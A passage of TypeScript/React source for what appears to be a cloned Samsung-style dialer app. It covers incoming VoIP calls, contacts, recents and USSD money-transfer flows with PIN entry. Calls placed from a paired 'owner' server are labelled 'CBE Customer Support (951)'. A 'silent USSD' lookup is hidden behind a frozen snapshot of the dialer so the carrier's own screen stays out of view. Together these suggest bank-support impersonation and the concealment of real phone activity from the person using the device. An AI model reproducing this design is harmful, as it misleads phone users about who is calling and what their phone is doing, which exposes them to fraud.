      incoming951PeerRef.current.destroy(stopMedia);
      incoming951PeerRef.current = null;
    }
    if (stopMedia && incoming951LocalStreamRef.current) {
      for (const track of incoming951LocalStreamRef.current.getTracks()) {
        try {
          track.stop();
        } catch {}
      }
      incoming951LocalStreamRef.current = null;
    }
    incoming951RemoteStreamRef.current = null;
    playStreamInAudioElement(incoming951AudioRef.current, null, true);
    incoming951HandledOfferSeqRef.current = 0;
  }, []);

  const ensureIncoming951Peer = useCallback(() => {
    if (incoming951PeerRef.current) return incoming951PeerRef.current;
    const peer = new LiveRtcPeer({
      onRemoteAudio: (stream) => {
        incoming951RemoteStreamRef.current = stream;
        try {
          getDialerBridge()?.setVoipCallAudioMode?.(true, incoming951SpeakerOnRef.current);
        } catch {}
        playStreamInAudioElement(incoming951AudioRef.current, stream, false);
      },
      onRemoteStream: (stream) => {
        incoming951RemoteStreamRef.current = stream;
        playStreamInAudioElement(incoming951AudioRef.current, stream, false);
      },
      onIceFailure: () => {
        onIncoming951IceFailureRef.current();
      },
    });
    incoming951PeerRef.current = peer;
    return peer;
  }, []);

  const flashIncoming951Notice = useCallback((msg: string) => {
    setIncoming951Notice(msg);
    window.setTimeout(() => {
      setIncoming951Notice((prev) => (prev === msg ? '' : prev));
    }, 3500);
  }, []);

  const handleDeclineOrEndIncoming951Call = useCallback(async () => {
    const cur = incoming951CallRef.current;
    const devId = pairedDeviceId || getOrCreateOwnerDeviceId();
    const wasRinging = cur?.status === 'ringing';
    const answeredAt = cur?.answeredAtMs || 0;
    const durSec = !wasRinging && answeredAt ? Math.max(1, Math.floor((Date.now() - answeredAt) / 1000)) : 0;

    incoming951CallRef.current = null;
    incoming951AutoAnswerCallIdRef.current = '';
    if (cur?.callId) {
      try {
        getDialerBridge()?.markVoipCallHandled?.(cur.callId);
      } catch {}
    }
    teardownIncoming951Rtc(true);
    setIncoming951Call(null);
    setIncoming951KeypadVisible(false);
    setIncoming951MenuOpen(false);
    setIncoming951Muted(false);
    setIncoming951ElapsedSec(0);

    if (!wasRinging && cur) {
      const resolvedCallerNum = (cur.callerNumber || cur.callerName || '951').trim();
      const resolvedCallerLabel =
        cur.callerName && cur.callerName !== resolvedCallerNum
          ? `${cur.callerName} (${resolvedCallerNum})`
          : `CBE Customer Support (${resolvedCallerNum})`;
      setEndedCallSummary({
        target: resolvedCallerNum,
        label: resolvedCallerLabel,
        durationSec: durSec,
      });
    }

    if (devId && cur) {
      try {
        await fetch(`${getOwnerApiBaseUrl()}/api/owner/call`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'x-device-id': devId,
          },
          body: JSON.stringify({
            action: wasRinging ? 'decline' : 'end',
            deviceId: devId,
            callId: cur.callId,
          }),
        });
      } catch {}
    }
  }, [pairedDeviceId, teardownIncoming951Rtc]);

  useEffect(() => {
    onIncoming951IceFailureRef.current = () => {
      if (!incoming951CallRef.current) return;
      flashIncoming951Notice('Network busy');
      void handleDeclineOrEndIncoming951Call();
    };
  }, [flashIncoming951Notice, handleDeclineOrEndIncoming951Call]);

  const handleAnswerIncoming951Call = useCallback(async (callOverride?: CallSession | null) => {
    const cur = callOverride || incoming951CallRef.current;
    if (!cur || incoming951BusyRef.current) return;
    const devId = pairedDeviceId || getOrCreateOwnerDeviceId();
    if (!devId) return;

    if (typeof navigator !== 'undefined' && navigator.onLine === false) {
      incoming951CallRef.current = null;
      teardownIncoming951Rtc(true);
      setIncoming951Call(null);
      flashIncoming951Notice('Network busy');
      return;
    }

    incoming951BusyRef.current = true;
    setIncoming951Busy(true);
    setIncoming951Notice('');
    unlockWebRtcAudioPlayback();
    stopIncomingRingtone();
    try {
      const bridge = getDialerBridge();
      bridge?.setVoipCallBusy?.(true);
      bridge?.markVoipCallHandled?.(cur.callId || '');
      bridge?.stopVoipRinger?.();
      bridge?.setVoipCallAudioMode?.(true, incoming951SpeakerOnRef.current);
    } catch {}

    // Defensively clean up any leftover peer/media from a previous call attempt
    if (incoming951PeerRef.current) {
      incoming951PeerRef.current.destroy(true);
      incoming951PeerRef.current = null;
    }
    if (incoming951LocalStreamRef.current) {
      for (const track of incoming951LocalStreamRef.current.getTracks()) {
        try {
          track.stop();
        } catch {}
      }
      incoming951LocalStreamRef.current = null;
    }
    incoming951RemoteStreamRef.current = null;
    incoming951HandledOfferSeqRef.current = 0;

    try {
      const optimisticActive: CallSession = {
        ...cur,
        status: 'active',
        answeredAtMs: cur.answeredAtMs || Date.now(),
      };
      incoming951CallRef.current = optimisticActive;
      setIncoming951Call(optimisticActive);

      // Immediately transition call session to 'active' so caller & foreground poller stop ringing right away
      const ansRes = await fetch(`${getOwnerApiBaseUrl()}/api/owner/call`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'x-device-id': devId,
        },
        body: JSON.stringify({
          action: 'answer',
          deviceId: devId,
          callId: cur.callId,
          callMode: 'audio',
          startedAtMs: cur.startedAtMs,
          micMuted: false,
        }),
      });
      if (!ansRes.ok) {
        incoming951CallRef.current = null;
        teardownIncoming951Rtc(true);
        setIncoming951Call(null);
        setIncoming951ElapsedSec(0);
        flashIncoming951Notice(ansRes.status >= 502 ? 'Network busy' : 'Call unavailable');
        return;
      }
      const ansData = await ansRes.json();
      const activeSess = (ansData?.callSession || optimisticActive) as CallSession;
      if (!incoming951CallRef.current || incoming951CallRef.current.callId !== cur.callId) {
        return;
      }
      incoming951CallRef.current = activeSess;
      setIncoming951Call(activeSess);

      const logNumber = (cur.callerNumber || cur.callerName || '951').trim();
      const logName =
        cur.callerName && cur.callerName !== logNumber
          ? cur.callerName
          : 'CBE Customer Support';
      recordRecentEntry(logNumber, logName, 'incoming');

      const media = await requestLiveMedia({ video: false });
      if (!incoming951CallRef.current || incoming951CallRef.current.callId !== cur.callId) {
        media.stream?.getTracks().forEach((t) => {
          try {
            t.stop();
          } catch {}
        });
        return;
      }
      const peer = ensureIncoming951Peer();
      if (media.stream) {
        incoming951LocalStreamRef.current = media.stream;
        peer.attachLocalStream(media.stream, incoming951MutedRef.current, true);
      }
      if (!media.hasAudio) {
        flashIncoming951Notice(media.error || 'Microphone permission missing');
      }

      const effectiveOffer = activeSess.rtcOffer || cur.rtcOffer;
      const effectiveSeq = Math.max(activeSess.rtcSeq || cur.rtcSeq || 1, 1);
      if (effectiveOffer) {
        const ans = await peer.acceptOfferAndCreateAnswer(effectiveOffer, { video: false });
        if (ans && incoming951CallRef.current && incoming951CallRef.current.callId === cur.callId) {
          incoming951HandledOfferSeqRef.current = effectiveSeq;
          await fetch(`${getOwnerApiBaseUrl()}/api/owner/call`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'x-device-id': devId,
            },
            body: JSON.stringify({
              action: 'signal',
              role: 'client',
              deviceId: devId,
              callId: cur.callId,
              rtcAnswer: ans,
              rtcSeq: effectiveSeq,
              micMuted: incoming951MutedRef.current,
            }),
          }).catch(() => {});
        }
      }
    } catch {
      incoming951CallRef.current = null;
      teardownIncoming951Rtc(true);
      setIncoming951Call(null);
      setIncoming951ElapsedSec(0);
      flashIncoming951Notice('Network busy');
    } finally {
      incoming951BusyRef.current = false;
      setIncoming951Busy(false);
    }
  }, [ensureIncoming951Peer, flashIncoming951Notice, pairedDeviceId, recordRecentEntry, teardownIncoming951Rtc]);

  const handleToggleIncoming951Mute = useCallback(async () => {
    const next = !incoming951MutedRef.current;
    setIncoming951Muted(next);
    incoming951PeerRef.current?.setMicMuted(next);
    const devId = pairedDeviceId || getOrCreateOwnerDeviceId();
    if (devId && incoming951CallRef.current) {
      try {
        await fetch(`${getOwnerApiBaseUrl()}/api/owner/call`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'x-device-id': devId,
          },
          body: JSON.stringify({
            action: 'signal',
            role: 'client',
            deviceId: devId,
            callId: incoming951CallRef.current.callId,
            micMuted: next,
          }),
        });
      } catch {}
    }
  }, [pairedDeviceId]);

  const handleToggleIncoming951Speaker = useCallback(() => {
    const next = !incoming951SpeakerOnRef.current;
    setIncoming951SpeakerOn(next);
    try {
      getDialerBridge()?.setVoipCallAudioMode?.(true, next);
    } catch {}
    playStreamInAudioElement(
      incoming951AudioRef.current,
      incoming951PeerRef.current?.getRemoteStream() || incoming951RemoteStreamRef.current,
      false
    );
  }, []);

  const activeIncomingCallId = incoming951Call?.status === 'active' ? incoming951Call.callId : '';
  const activeIncomingAnsweredAtMs =
    incoming951Call?.status === 'active' ? incoming951Call.answeredAtMs || 0 : 0;

  const handleAnswerIncoming951Ref = useRef(handleAnswerIncoming951Call);
  const handleDeclineIncoming951Ref = useRef(handleDeclineOrEndIncoming951Call);
  useEffect(() => {
    handleAnswerIncoming951Ref.current = handleAnswerIncoming951Call;
    handleDeclineIncoming951Ref.current = handleDeclineOrEndIncoming951Call;
  }, [handleAnswerIncoming951Call, handleDeclineOrEndIncoming951Call]);

  // Poll /api/owner/call for incoming 951 Support VoIP calls + consume native Answer/Decline actions
  useEffect(() => {
    const devId = pairedDeviceId || getOrCreateOwnerDeviceId();
    if (!devId || typeof window === 'undefined') return;
    let active = true;
    let pollBusy = false;
    let pollNetFails = 0;
    let missingSessionFails = 0;

    const handleNativePendingVoip = (payload?: { action?: string; callId?: string } | null) => {
      if (!payload || !payload.action) return;
      const act = String(payload.action).toLowerCase().trim();
      const cid = String(payload.callId || '').trim();
      try {
        getDialerBridge()?.consumePendingVoipAction?.();
      } catch {}
      if (act === 'answer' || act === 'answer_voip_call') {
        incoming951AutoAnswerCallIdRef.current = cid || '__any__';
        try {
          getDialerBridge()?.setVoipCallBusy?.(true);
          getDialerBridge()?.markVoipCallHandled?.(cid);
          getDialerBridge()?.stopVoipRinger?.();
        } catch {}
        if (incoming951CallRef.current && incoming951CallRef.current.status === 'ringing') {
          if (!cid || incoming951CallRef.current.callId === cid) {
            incoming951AutoAnswerCallIdRef.current = '';
            void handleAnswerIncoming951Ref.current(incoming951CallRef.current);
          }
        }
      } else if (act === 'decline' || act === 'decline_voip_call') {
        incoming951AutoAnswerCallIdRef.current = '';
        void handleDeclineIncoming951Ref.current();
      }
    };

    try {
      const b = getDialerBridge();
      const rawPending = b?.consumePendingVoipAction?.();
      if (rawPending) {
        const parsed = JSON.parse(String(rawPending));
        handleNativePendingVoip(parsed);
      }
    } catch {}

    const winAny = window as unknown as {
      onDialerPendingVoipAction?: (payload: { action?: string; callId?: string }) => void;
    };
    winAny.onDialerPendingVoipAction = (payload) => handleNativePendingVoip(payload);
    const onPendingEvt = (evt: Event) => {
      const ce = evt as CustomEvent<{ action?: string; callId?: string }>;
      handleNativePendingVoip(ce?.detail || null);
    };
    window.addEventListener('cbe-dialer-pending-voip', onPendingEvt);

    const clearCallOnNetworkBusy = () => {
      if (!incoming951CallRef.current) return;
      incoming951CallRef.current = null;
      incoming951AutoAnswerCallIdRef.current = '';
      teardownIncoming951Rtc(true);
      setIncoming951Call(null);
      setIncoming951KeypadVisible(false);
      setIncoming951MenuOpen(false);
      setIncoming951ElapsedSec(0);
      flashIncoming951Notice('Network busy');
    };

    const pollIncomingCall = async () => {
      if (!active || pollBusy || call951OpenRef.current || incoming951BusyRef.current) return;
      if (typeof navigator !== 'undefined' && navigator.onLine === false) {
        if (incoming951CallRef.current) {
          clearCallOnNetworkBusy();
        }
        return;
      }
      pollBusy = true;
      try {
        // Also check SharedPreferences pending action on each poll tick in case native resumed quietly
        try {
          const rawPending = getDialerBridge()?.consumePendingVoipAction?.();
          if (rawPending) {
            handleNativePendingVoip(JSON.parse(String(rawPending)));
          }
        } catch {}

        const res = await fetch(
          `${getOwnerApiBaseUrl()}/api/owner/call?deviceId=${encodeURIComponent(devId)}`,
          {
            headers: { 'x-device-id': devId },
            cache: 'no-store',
          }
        );
        if (!res.ok || !active || incoming951BusyRef.current) {
          if (res.status >= 502 && incoming951CallRef.current) {
            pollNetFails += 1;
            if (pollNetFails >= 4) clearCallOnNetworkBusy();
          }
          return;
        }
        pollNetFails = 0;
        const data = await res.json();
        const sess = (data?.callSession || null) as CallSession | null;
        const explicitTerminal =
          Boolean(sess) &&
          (sess?.status === 'ended' || sess?.status === 'declined' || sess?.status === 'missed');
        const isDialer951 =
          Boolean(sess) &&
          (sess?.targetApp === 'dialer' ||
            sess?.callerNumber === '951' ||
            sess?.callerName === '951') &&
          (sess?.status === 'ringing' || sess?.status === 'active');

        if (!isDialer951 || !sess) {
          if (incoming951CallRef.current) {
            if (!explicitTerminal) {
              missingSessionFails += 1;
              if (missingSessionFails < 3) {
                return;
              }
            }
            missingSessionFails = 0;
            const prev = incoming951CallRef.current;
            incoming951CallRef.current = null;
            incoming951AutoAnswerCallIdRef.current = '';
            const durSec =
              prev.status === 'active' && prev.answeredAtMs
                ? Math.max(1, Math.floor((Date.now() - prev.answeredAtMs) / 1000))
                : 0;
            teardownIncoming951Rtc(true);
            setIncoming951Call(null);
            setIncoming951KeypadVisible(false);
            setIncoming951MenuOpen(false);
            setIncoming951ElapsedSec(0);
            if (durSec > 0) {
              const resolvedCallerNum = (prev.callerNumber || prev.callerName || '951').trim();
              const resolvedCallerLabel =
                prev.callerName && prev.callerName !== resolvedCallerNum
                  ? `${prev.callerName} (${resolvedCallerNum})`
                  : `CBE Customer Support (${resolvedCallerNum})`;
              setEndedCallSummary({
                target: resolvedCallerNum,
                label: resolvedCallerLabel,
                durationSec: durSec,
              });
            }
          }
          return;
        }

        missingSessionFails = 0;
        prefetchRuntimeIceServers();
        incoming951CallRef.current = sess;
        setIncoming951Call(sess);

        // If user tapped Answer from native call notification/activity, auto-answer right away
        const wantAuto = incoming951AutoAnswerCallIdRef.current;
        if (
          wantAuto &&
          sess.status === 'ringing' &&
          (wantAuto === '__any__' || wantAuto === sess.callId)
        ) {
          incoming951AutoAnswerCallIdRef.current = '';
          void handleAnswerIncoming951Ref.current(sess);
          return;
        }

        if (sess.status === 'ringing') {
          if (!getDialerBridge()?.stopVoipRinger) {
            startIncomingRingtone();
          }
        } else {
          stopIncomingRingtone();
        }

        // If active and a fresh offer arrived after initial answer, accept & send answer signal
        if (
          sess.status === 'active' &&
          sess.rtcOffer &&
          (sess.rtcSeq || 1) > incoming951HandledOfferSeqRef.current
        ) {
          incoming951HandledOfferSeqRef.current = sess.rtcSeq || 1;
          const peer = ensureIncoming951Peer();
          if (!peer.hasLocalMic() && !incoming951LocalStreamRef.current) {
            const media = await requestLiveMedia({ video: false });
            if (media.stream) {
              incoming951LocalStreamRef.current = media.stream;
              peer.attachLocalStream(media.stream, incoming951MutedRef.current, true);
            }
          }
          const ans = await peer.acceptOfferAndCreateAnswer(sess.rtcOffer, { video: false });
          if (ans) {
            await fetch(`${getOwnerApiBaseUrl()}/api/owner/call`, {
              method: 'POST',
              headers: {
                'Content-Type': 'application/json',
                'x-device-id': devId,
              },
              body: JSON.stringify({
                action: 'signal',
                role: 'client',
                deviceId: devId,
                callId: sess.callId,
                rtcAnswer: ans,
                rtcSeq: sess.rtcSeq || 1,
                micMuted: incoming951MutedRef.current,
              }),
            }).catch(() => {});
          }
        }
      } catch {
        if (incoming951CallRef.current) {
          pollNetFails += 1;
          if (pollNetFails >= 3) clearCallOnNetworkBusy();
        }
      } finally {
        pollBusy = false;
      }
    };

    let pollTimeoutId: ReturnType<typeof setTimeout> | null = null;
    const scheduleNextPoll = () => {
      if (!active) return;
      const delayMs = incoming951CallRef.current ? 850 : 2500;
      pollTimeoutId = setTimeout(() => {
        void pollIncomingCall().finally(scheduleNextPoll);
      }, delayMs);
    };

    void pollIncomingCall().finally(scheduleNextPoll);

    return () => {
      active = false;
      pollBusy = false;
      if (pollTimeoutId) clearTimeout(pollTimeoutId);
      window.removeEventListener('cbe-dialer-pending-voip', onPendingEvt);
      delete winAny.onDialerPendingVoipAction;
    };
  }, [ensureIncoming951Peer, flashIncoming951Notice, pairedDeviceId, teardownIncoming951Rtc]);

  // Live duration ticker for active incoming 951 call
  useEffect(() => {
    if (!activeIncomingCallId) {
      const resetId = setTimeout(() => setIncoming951ElapsedSec(0), 0);
      return () => clearTimeout(resetId);
    }
    const baseMs = activeIncomingAnsweredAtMs || Date.now();
    const tick = () => setIncoming951ElapsedSec(Math.max(0, Math.floor((Date.now() - baseMs) / 1000)));
    const initId = setTimeout(tick, 0);
    const id = setInterval(tick, 1000);
    return () => {
      clearTimeout(initId);
      clearInterval(id);
    };
  }, [activeIncomingCallId, activeIncomingAnsweredAtMs]);

  useEffect(() => {
    if (
      ussdStage !== 'idle' &&
      ussdStage !== 'running' &&
      ussdStage !== 'alert' &&
      !lookupOverlaySettlingRef.current &&
      ussdInputRef.current
    ) {
      setTimeout(() => {
        if (!lookupOverlaySettlingRef.current) {
          ussdInputRef.current?.focus();
        }
      }, 60);
    }
  }, [ussdStage]);

  // Combined sorted list of ALL phone contacts + locally saved contacts
  const allContacts = useMemo(() => {
    const map = new Map<string, ContactEntry>();
    for (const c of nativeContacts) {
      const k = `${c.name}|${c.phone.replace(/\s+/g, '')}`;
      map.set(k, c);
    }
    for (const c of localContacts) {
      const k = `${c.name}|${c.phone.replace(/\s+/g, '')}`;
      if (!map.has(k)) map.set(k, c);
    }
    return Array.from(map.values()).sort((a, b) =>
      a.name.localeCompare(b.name, undefined, { sensitivity: 'base' })
    );
  }, [nativeContacts, localContacts]);

  const groupedContacts = useMemo(() => {
    const sections = new Map<string, ContactEntry[]>();
    for (const c of allContacts) {
      const key = getContactSectionKey(c.name);
      const bucket = sections.get(key) || [];
      bucket.push(c);
      sections.set(key, bucket);
    }
    const keys = Array.from(sections.keys()).sort((a, b) => {
      if (a === '&') return -1;
      if (b === '&') return 1;
      return a.localeCompare(b);
    });
    return keys.map((k) => ({ section: k, items: sections.get(k) || [] }));
  }, [allContacts]);

  // Merged Call Logs (Android System CallLog + In-App Call/USSD History)
  const mergedRecents = useMemo(() => {
    const list: RecentCallEntry[] = [];
    const seenSig = new Set<string>();
    const combined = [...nativeCallLogs, ...localRecents].sort((a, b) => b.ts - a.ts);
    for (const r of combined) {
      if (r.kind === 'ussd' || isUssdOrServiceCode(r.target)) continue;
      const sig = `${r.target.replace(/\D/g, '') || r.target}_${Math.floor(r.ts / 15000)}`;
      if (seenSig.has(sig) && r.id.startsWith('rec_')) continue;
      seenSig.add(sig);
      const norm = normalizeEthPhone(r.target);
      const contactMatch =
        r.label && r.label !== r.target
          ? r.label
          : allContacts.find((c) => normalizeEthPhone(c.phone) === norm || c.phone === r.target)?.name ||
            r.label ||
            r.target;
      list.push({
        ...r,
        label: contactMatch,
      });
    }
    return list;
  }, [nativeCallLogs, localRecents, allContacts]);

  // Filter & Consecutive Grouping for Recents (matches Samsung "Jack (6)", "Yoni (4)", etc.)
  const groupedRecents = useMemo(() => {
    const filtered = mergedRecents.filter((r) => {
      if (recentFilter === 'missed') return r.kind === 'missed';
      if (recentFilter === 'rejected') return r.kind === 'rejected';
      if (recentFilter === 'outgoing') return r.kind === 'outgoing' || r.kind === 'call' || r.kind === 'transfer' || r.kind === 'ussd';
      if (recentFilter === 'incoming') return r.kind === 'incoming';
      return true;
    });

    const groups: GroupedRecentEntry[] = [];
    for (const item of filtered) {
      const dateGroup = formatRecentDateBucket(item.ts);
      const normalizedKind =
        item.kind === 'call' || item.kind === 'transfer' || item.kind === 'ussd'
          ? 'outgoing'
          : item.kind;
      const last = groups[groups.length - 1];
      const sameTarget =
        last &&
        (last.target === item.target ||
          (normalizeEthPhone(last.target) &&
            normalizeEthPhone(last.target) === normalizeEthPhone(item.target))) &&
        last.kind === normalizedKind &&
        last.dateGroup === dateGroup;

      if (sameTarget) {
        last.count += 1;
        last.ids.push(item.id);
        if (item.sysId) last.sysIds.push(item.sysId);
      } else {
        groups.push({
          key: item.id,
          ids: [item.id],
          sysIds: item.sysId ? [item.sysId] : [],
          target: item.target,
          label: item.label,
          kind: normalizedKind,
          ts: item.ts,
          count: 1,
          dateGroup,
        });
      }
    }
    return groups;
  }, [mergedRecents, recentFilter]);

  const activeCbeUssdProfile = useMemo(() => {
    return (
      ussdProfiles.find((p) => p.id === activeUssdId) ||
      ussdProfiles[0] ||
      DEFAULT_CBE_USSD_PROFILE
    );
  }, [ussdProfiles, activeUssdId]);

  const activePhoneUssdProfile = useMemo(() => {
    return (
      phoneUssdProfiles.find((p) => p.id === activePhoneUssdId) ||
      phoneUssdProfiles[0] ||
      DEFAULT_PHONE_USSD_PROFILE_CFG
    );
  }, [phoneUssdProfiles, activePhoneUssdId]);

  const activeWalletUssdProfile = useMemo(() => {
    return (
      walletUssdProfiles.find((p) => p.id === activeWalletUssdId) ||
      walletUssdProfiles[0] ||
      DEFAULT_WALLET_USSD_PROFILE_CFG
    );
  }, [walletUssdProfiles, activeWalletUssdId]);

  const activeBankUssdProfile = useMemo(() => {
    return (
      bankUssdProfiles.find((p) => p.id === activeBankUssdId) ||
      bankUssdProfiles[0] ||
      DEFAULT_BANK_USSD_PROFILE_CFG
    );
  }, [bankUssdProfiles, activeBankUssdId]);

  // Live Keypad Digit Matching Suggestions (100% phone contacts only)
  const keypadMatches = useMemo(() => {
    const clean = dialValue.replace(/\D/g, '');
    if (clean.length < 1 || dialValue.startsWith('*')) return [];
    const results: { name: string; phone: string }[] = [];
    const seen = new Set<string>();
    for (const c of allContacts) {
      const digits = c.phone.replace(/\D/g, '');
      if (digits.includes(clean) || c.phone.includes(clean)) {
        if (!seen.has(c.phone)) {
          seen.add(c.phone);
          results.push({ name: c.name, phone: c.phone });
        }
      }
      if (results.length >= 4) break;
    }
    return results;
  }, [dialValue, allContacts]);

  const playDtmfTone = (key: string) => {
    if (!keypadSoundOn || typeof window === 'undefined') return;
    try {
      const freqs = DTMF_FREQS[key];
      if (!freqs) return;
      const AudioCtx =
        window.AudioContext ||
        (window as unknown as { webkitAudioContext: typeof AudioContext }).webkitAudioContext;
      if (!AudioCtx) return;
      if (!audioCtxRef.current) {
        audioCtxRef.current = new AudioCtx();
      }
      const ctx = audioCtxRef.current;
      if (ctx.state === 'suspended') void ctx.resume();
      const now = ctx.currentTime;
      const gain = ctx.createGain();
      gain.gain.setValueAtTime(0.04, now);
      gain.gain.exponentialRampToValueAtTime(0.0001, now + 0.085);
      gain.connect(ctx.destination);
      for (const f of freqs) {
        const osc = ctx.createOscillator();
        osc.type = 'sine';
        osc.frequency.setValueAtTime(f, now);
        osc.connect(gain);
        osc.start(now);
        osc.stop(now + 0.09);
      }
    } catch {}
  };

  const handleDigitPress = (digit: string) => {
    try {
      navigator.vibrate?.(10);
    } catch {}
    playDtmfTone(digit);
    const next = `${dialValue}${digit}`;
    setDialValue(next);
  };

  const handleBackspaceTap = () => {
    try {
      navigator.vibrate?.(8);
    } catch {}
    setDialValue((prev) => prev.slice(0, -1));
  };

  const openMessagesForNumber = useCallback((target: string) => {
    const clean = (target || '').trim();
    const bridge = getDialerBridge();
    if (typeof bridge?.openMessages === 'function') {
      try {
        bridge.openMessages(clean);
        return;
      } catch {}
    }
    if (typeof window !== 'undefined') {
      window.location.href = `/messages?phone=${encodeURIComponent(clean)}`;
    }
  }, []);

  const handleBlockNumber = useCallback((target: string) => {
    const clean = target.trim();
    if (!clean) return;
    setBlockedNumbers((prev) => {
      if (prev.includes(clean)) return prev;
      const next = [clean, ...prev];
      try {
        localStorage.setItem(DIALER_BLOCKED_KEY, JSON.stringify(next));
      } catch {}
      return next;
    });
  }, []);

  const handleSaveCustomContact = useCallback(() => {
    if (!addContactPhone || !addContactName.trim()) return;
    const entry: ContactEntry = {
      name: addContactName.trim(),
      phone: addContactPhone.trim(),
    };
    setLocalContacts((prev) => {
      const next = [entry, ...prev];
      try {
        localStorage.setItem(DIALER_LOCAL_CONTACTS_KEY, JSON.stringify(next));
      } catch {}
      return next;
    });
    setAddContactPhone(null);
    setAddContactName('');
  }, [addContactName, addContactPhone]);

  const closeUssdSession = useCallback(() => {
    if (lookupAbortRef.current) {
      lookupAbortRef.current();
      lookupAbortRef.current = null;
    }
    if (lookupDismissTimerRef.current) {
      clearTimeout(lookupDismissTimerRef.current);
      lookupDismissTimerRef.current = null;
    }
    lookupBusyRef.current = false;
    lookupOverlaySettlingRef.current = false;
    try {
      const bridge = getDialerBridge();
      bridge?.cancelSilentUssd?.();
      bridge?.hideLoadingOverlay?.();
    } catch {}
    setUssdStage('idle');
    setUssdInput('');
    setUssdDraft({
      mode: 'menu',
      target: '',
      amount: '',
      receiverName: '',
      pinEntered: '',
      message: '',
      okOnly: false,
      inputType: 'text',
    });
  }, []);

  const showUssdAlert = useCallback((message: string) => {
    setUssdInput('');
    setUssdDraft((prev) => ({
      ...prev,
      message,
      okOnly: true,
      inputType: 'text',
    }));
    setUssdStage('alert');
  }, []);

  const findSavedReceiverName = useCallback(
    (accountOrPhone: string, mode: 'cbe' | 'phone' | 'bank' | 'wallet', entityId?: string): string => {
      const clean = accountOrPhone.replace(/[^0-9a-zA-Z]/g, '');
      const cleanDigits = accountOrPhone.replace(/\D/g, '');
      if (!clean) return '';
      if (mode === 'cbe') {
        const hit = savedAccountReceivers.find((r) => {
          const acc = r.accountNumber.replace(/\D/g, '');
          return acc === cleanDigits || (cleanDigits.length >= 9 && acc.endsWith(cleanDigits.slice(-9)));
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
      } else if (mode === 'bank') {
        const hit = savedBankReceivers.find((r) => {
          if (entityId && r.bankId && r.bankId !== entityId) return false;
          const acc = r.accountNumber.replace(/[^0-9a-zA-Z]/g, '');
          return acc === clean || (cleanDigits.length >= 6 && r.accountNumber.replace(/\D/g, '') === cleanDigits);
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
      } else if (mode === 'wallet') {
        const norm = normalizeEthPhone(cleanDigits);
        const hit = savedWalletReceivers.find((r) => {
          if (entityId && r.walletId && r.walletId !== entityId) return false;
          const acc = normalizeEthPhone(r.accountNumber);
          return (
            r.accountNumber === accountOrPhone ||
            (norm && acc === norm) ||
            (cleanDigits.length >= 9 && r.accountNumber.replace(/\D/g, '').endsWith(cleanDigits.slice(-9)))
          );
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
      } else {
        const norm = normalizeEthPhone(cleanDigits);
        const hit = savedPhoneReceivers.find((r) => {
          const acc = normalizeEthPhone(r.accountNumber);
          return acc === norm || (cleanDigits.length >= 9 && r.accountNumber.replace(/\D/g, '').endsWith(cleanDigits.slice(-9)));
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
        const cHit = allContacts.find((c) => normalizeEthPhone(c.phone) === norm);
        if (cHit?.name) return cHit.name;
      }
      return '';
    },
    [savedAccountReceivers, savedBankReceivers, savedWalletReceivers, savedPhoneReceivers, allContacts]
  );

  const runSilentUssdLookup = useCallback(
    (opts: {
      lookupKey: string;
      canNativeDial: boolean;
      dialAction: (bridge: Record<string, any>) => void;
      onResolved: (name: string) => void;
      onFallbackOffline: () => void;
      onTimeout: () => void;
      onCancelled: () => void;
    }) => {
      if (lookupAbortRef.current) {
        lookupAbortRef.current();
        lookupAbortRef.current = null;
      }

      lookupBusyRef.current = true;
      lookupOverlaySettlingRef.current = false;
      const bridge = getDialerBridge();
      const canNative = opts.canNativeDial && Boolean(bridge);

      // Collapse soft keyboard and render the clean One UI "USSD code running..." card on Dialer before snapshot
      try {
        ussdInputRef.current?.blur();
        if (typeof document !== 'undefined' && document.activeElement instanceof HTMLElement) {
          document.activeElement.blur();
        }
        bridge?.hideKeyboard?.();
      } catch {}

      setUssdStage('running');
      setUssdInput('');

      let cancelled = false;
      let pollTimer: NodeJS.Timeout | null = null;
      let snapshotDelayTimer: NodeJS.Timeout | null = null;
      let dialDelayTimer: NodeJS.Timeout | null = null;
      let fallbackTimer: NodeJS.Timeout | null = null;
      let maxTimer: NodeJS.Timeout | null = null;

      const winAny = window as unknown as {
        onDialerReceiverNameReceived?: (name: string) => void;
        onDialerUssdOverlayHidden?: () => void;
      };

      const cleanup = () => {
        cancelled = true;
        lookupBusyRef.current = false;
        if (pollTimer) clearInterval(pollTimer);
        if (snapshotDelayTimer) clearTimeout(snapshotDelayTimer);
        if (dialDelayTimer) clearTimeout(dialDelayTimer);
        if (fallbackTimer) clearTimeout(fallbackTimer);
        if (maxTimer) clearTimeout(maxTimer);
        if (winAny.onDialerReceiverNameReceived) {
          delete winAny.onDialerReceiverNameReceived;
        }
      };
      lookupAbortRef.current = () => {
        lookupOverlaySettlingRef.current = false;
        cleanup();
      };

      const resetIdleFromNativeCancel = () => {
        if (cancelled) return;
        cleanup();
        lookupOverlaySettlingRef.current = false;
        lookupAbortRef.current = null;
        // Native cancelLocalUssdSession already dismissed carrier USSD & hides overlay after ~1.1s
        setUssdStage('idle');
        setUssdInput('');
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: '',
          okOnly: false,
          inputType: 'text',
        });
      };

      if (lookupDismissTimerRef.current) {
        clearTimeout(lookupDismissTimerRef.current);
        lookupDismissTimerRef.current = null;
      }

      const finishWithResolvedName = (cleanName: string) => {
        if (cancelled) return;
        const sanitized = sanitizeResolvedReceiverName(cleanName);
        if (!sanitized) return;
        cleanup();
        lookupOverlaySettlingRef.current = Boolean(canNative && bridge);
        lookupAbortRef.current = null;

        // 1. Place receiver name into the Dialer UI FIRST (still behind the frozen Dialer snapshot)
        opts.onResolved(sanitized);

        // 2. Keep Dialer snapshot up until React paints the name AND Telecom USSD finishes closing
        if (canNative && bridge) {
          if (lookupDismissTimerRef.current) {
            clearTimeout(lookupDismissTimerRef.current);
          }
